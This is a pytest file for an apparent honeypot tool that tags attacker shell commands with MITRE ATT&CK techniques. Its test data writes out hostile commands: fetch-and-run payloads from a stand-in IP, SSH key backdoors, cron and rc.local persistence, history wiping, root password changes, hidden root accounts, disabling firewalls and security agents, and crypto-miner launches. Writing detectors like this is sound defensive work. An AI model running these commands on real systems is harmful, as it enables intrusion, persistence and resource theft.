import pytest
from helpers import make_session, tags

from honeylab.rules import writes
from honeylab.shell import split_commands


@pytest.mark.parametrize(
    ("line", "paths"),
    [
        ("echo k >> ~/.ssh/authorized_keys", ["~/.ssh/authorized_keys"]),
        ("echo k > /etc/rc.local", ["/etc/rc.local"]),
        ("cat < /etc/passwd", []),
        ("echo k | tee -a /etc/crontab /tmp/x", ["/etc/crontab", "/tmp/x"]),
        ("cp /tmp/a /etc/init.d/a", ["/etc/init.d/a"]),
        ("mv -f a b", ["b"]),
        ("ln -sf /dev/null ~/.bash_history", ["~/.bash_history"]),
        ("sed -i 's/x/y/' ~/.bashrc", ["~/.bashrc"]),
        ("sed 's/x/y/' ~/.bashrc", []),
        ("cp onlyone", []),
        ("ls -la", []),
    ],
)
def test_writes(line, paths):
    cmd = split_commands(line)[-1]  # the last command of a pipeline
    assert writes(cmd) == paths


def test_no_commands_no_command_tags():
    assert tags(make_session(["ls", "cd /tmp", "pwd", "exit"])) == {}


# --- T1082 system information discovery --------------------------------------------------


@pytest.mark.parametrize(
    "line",
    [
        "uname -a",
        "cat /proc/cpuinfo | grep name | wc -l",
        "grep -c ^processor /proc/cpuinfo",
        "free -m",
        "lscpu",
        "/usr/bin/nproc",
        "head -1 < /proc/meminfo",
        "cat /etc/os-release",
    ],
)
def test_discovery(line):
    assert tags(make_session([line]))["T1082"] == [line]


@pytest.mark.parametrize("line", ["ls /proc", "echo uname", "cat /etc/passwd", "cd /proc"])
def test_not_discovery(line):
    assert "T1082" not in tags(make_session([line]))


# --- T1105 ingress tool transfer ---------------------------------------------------------


@pytest.mark.parametrize(
    "line",
    [
        "cd /tmp; wget http://198.51.100.20/x86; chmod +x x86; ./x86",
        "busybox wget http://198.51.100.20/x86",
        "tftp -g -r x86 198.51.100.20",
        "curl -O http://198.51.100.20/x86",
        "curl -s http://198.51.100.20/x86 -o /tmp/x",
        "curl http://198.51.100.20/x86 > /tmp/x",
        "curl -fsSL http://198.51.100.20/i.sh | sh",
        "scp user@198.51.100.20:/x /tmp/x",
    ],
)
def test_ingress_tool_transfer(line):
    assert tags(make_session([line]))["T1105"] == [line]


@pytest.mark.parametrize("line", ["curl ipinfo.io", "wget", "echo wget http://x"])
def test_not_ingress(line):
    assert "T1105" not in tags(make_session([line]))


def test_cowrie_download_record_is_evidence():
    from helpers import T0

    from honeylab.sessions import Download

    s = make_session()
    s.downloads = [
        Download(T0, "http://198.51.100.20/x", "ab" * 32),
        Download(T0, "http://y/z", None, True),
    ]
    assert tags(s)["T1105"] == ["http://198.51.100.20/x (" + "ab" * 32 + ")", "http://y/z (failed)"]


# --- T1098.004 SSH authorized keys -------------------------------------------------------

MDRFCKR = (
    "cd ~; chattr -ia .ssh; lockr -ia .ssh; cd ~ && rm -rf .ssh && mkdir .ssh && "
    'echo "ssh-rsa AAAAB3NzaC1yc2E mdrfckr">>.ssh/authorized_keys && chmod -R go= ~/.ssh'
)


@pytest.mark.parametrize(
    "line",
    [
        MDRFCKR,
        "echo ssh-rsa AAAA > /root/.ssh/authorized_keys",
        "echo ssh-rsa AAAA | tee -a ~/.ssh/authorized_keys2",
        "cp /tmp/k ~/.ssh/authorized_keys",
    ],
)
def test_authorized_keys(line):
    assert tags(make_session([line]))["T1098.004"] == [line]


@pytest.mark.parametrize(
    "line", ["cat ~/.ssh/authorized_keys", "ls -la .ssh", "echo authorized_keys"]
)
def test_not_authorized_keys(line):
    assert "T1098.004" not in tags(make_session([line]))


# --- T1053.003 cron ----------------------------------------------------------------------


@pytest.mark.parametrize(
    "line",
    [
        '(crontab -l; echo "* * * * * /tmp/.x") | crontab -',
        "crontab /tmp/cron.txt",
        "crontab -r",
        'echo "* * * * * /tmp/.x" | crontab',
        'echo "*/5 * * * * root /tmp/x" >> /etc/crontab',
        "cp /tmp/x /etc/cron.hourly/x",
        "echo job > /var/spool/cron/root",
    ],
)
def test_cron(line):
    assert tags(make_session([line]))["T1053.003"] == [line]


@pytest.mark.parametrize("line", ["crontab -l", "cat /etc/crontab", "crontab -l -u root"])
def test_not_cron(line):
    assert "T1053.003" not in tags(make_session([line]))


# --- T1037.004 RC scripts ----------------------------------------------------------------


@pytest.mark.parametrize(
    "line",
    [
        "echo /tmp/.x >> /etc/rc.local",
        "cp /tmp/x /etc/init.d/sshd2",
        "sed -i '/exit 0/i /tmp/.x' /etc/rc.d/rc.local",
    ],
)
def test_rc_scripts(line):
    assert tags(make_session([line]))["T1037.004"] == [line]


@pytest.mark.parametrize("line", ["cat /etc/rc.local", "ls /etc/init.d/"])
def test_not_rc_scripts(line):
    assert "T1037.004" not in tags(make_session([line]))


# --- T1546.004 shell configuration -------------------------------------------------------


@pytest.mark.parametrize(
    "line",
    [
        "echo '/tmp/.x &' >> ~/.bashrc",
        "echo /tmp/.x >> /root/.profile",
        "cp /tmp/x /etc/profile.d/x.sh",
    ],
)
def test_shell_config(line):
    assert tags(make_session([line]))["T1546.004"] == [line]


@pytest.mark.parametrize("line", ["cat ~/.bashrc", "source ~/.bashrc"])
def test_not_shell_config(line):
    assert "T1546.004" not in tags(make_session([line]))


# --- T1070.003 clear command history -----------------------------------------------------


@pytest.mark.parametrize(
    "line",
    [
        "history -c",
        "unset HISTFILE",
        "export HISTFILE=/dev/null",
        "HISTSIZE=0",
        "env HISTFILE=/dev/null bash",
        "rm -rf ~/.bash_history",
        "cat /dev/null > ~/.bash_history",
        "ln -sf /dev/null ~/.bash_history",
        "shred -u /root/.bash_history",
    ],
)
def test_clear_history(line):
    assert tags(make_session([line]))["T1070.003"] == [line]


@pytest.mark.parametrize(
    "line", ["history", "cat ~/.bash_history", "HISTSIZE=1000", "echo HISTFILE"]
)
def test_not_clear_history(line):
    assert "T1070.003" not in tags(make_session([line]))


# --- T1531 account access removal --------------------------------------------------------


@pytest.mark.parametrize(
    "line",
    [
        'echo "root:Xk9#p2" | chpasswd',
        'echo -e "Xk9#p2\nXk9#p2" | passwd',
        "passwd root",
        "usermod -p '$6$abc' root",
    ],
)
def test_account_access_removal(line):
    assert tags(make_session([line]))["T1531"] == [line]


@pytest.mark.parametrize("line", ["passwd -S root", "cat /etc/passwd", "usermod -aG wheel x"])
def test_not_account_access_removal(line):
    assert "T1531" not in tags(make_session([line]))


# --- T1136.001 create local account ------------------------------------------------------


@pytest.mark.parametrize(
    "line",
    [
        "useradd -o -u 0 -g 0 -M -d /root -s /bin/bash sysadm",
        "adduser --disabled-password gopher",
        "echo 'x:$1$abc:0:0::/root:/bin/sh' >> /etc/passwd",
    ],
)
def test_create_account(line):
    assert tags(make_session([line]))["T1136.001"] == [line]


@pytest.mark.parametrize("line", ["cat /etc/passwd", "useradd", "id"])
def test_not_create_account(line):
    assert "T1136.001" not in tags(make_session([line]))


# --- T1222.002 permissions (immutable flags) ---------------------------------------------


@pytest.mark.parametrize("line", [MDRFCKR, "chattr +i /tmp/.x", "chattr -R -ia ~/.ssh"])
def test_immutable_flags(line):
    assert tags(make_session([line]))["T1222.002"] == [line]


@pytest.mark.parametrize("line", ["chmod +x x86", "lsattr ~/.ssh", "chattr"])
def test_not_immutable_flags(line):
    assert "T1222.002" not in tags(make_session([line]))


# --- T1562.001 disable security tools ----------------------------------------------------


@pytest.mark.parametrize(
    "line",
    [
        "setenforce 0",
        "systemctl stop apparmor",
        "systemctl disable --now auditd",
        "service aegis stop",
        "pkill -9 AliYunDun",
        "killall YunJing",
        "/usr/local/aegis/uninstall.sh",
    ],
)
def test_disable_security_tools(line):
    assert tags(make_session([line]))["T1562.001"] == [line]


@pytest.mark.parametrize(
    "line", ["setenforce 1", "getenforce", "systemctl status auditd", "systemctl stop nginx"]
)
def test_not_disable_security_tools(line):
    assert "T1562.001" not in tags(make_session([line]))


# --- T1562.004 disable firewall ----------------------------------------------------------


@pytest.mark.parametrize(
    "line",
    [
        "iptables -F",
        "iptables -P INPUT ACCEPT",
        "ufw disable",
        "systemctl stop firewalld",
        "service iptables stop",
        "nft flush ruleset",
    ],
)
def test_disable_firewall(line):
    assert tags(make_session([line]))["T1562.004"] == [line]


@pytest.mark.parametrize("line", ["iptables -L", "ufw status", "systemctl status firewalld"])
def test_not_disable_firewall(line):
    assert "T1562.004" not in tags(make_session([line]))


# --- T1496 resource hijacking ------------------------------------------------------------


@pytest.mark.parametrize(
    "line",
    [
        "./xmrig -o pool.supportxmr.com:443 -u 4ABC -k --tls",
        "nohup ./.x/minerd -a cryptonight -o stratum+tcp://203.0.113.9:3333 &",
        "pkill -9 xmrig; killall -9 kdevtmpfsi minerd",
        "wget http://198.51.100.20/xmrig-6.21.0-linux-static-x64.tar.gz",
        "./sshd -o gulf.moneroocean.stream:10128 -u 4ABC",
    ],
)
def test_resource_hijacking(line):
    assert tags(make_session([line]))["T1496"] == [line]


@pytest.mark.parametrize("line", ["top", "ps aux | grep -v grep", "./x86", "uname -m"])
def test_not_resource_hijacking(line):
    assert "T1496" not in tags(make_session([line]))


def test_miner_download_record_is_evidence():
    from helpers import T0

    from honeylab.sessions import Download

    s = make_session()
    s.downloads = [Download(T0, "http://198.51.100.20/XMRig.tar.gz", "ab" * 32)]
    assert tags(s)["T1496"] == ["http://198.51.100.20/XMRig.tar.gz"]
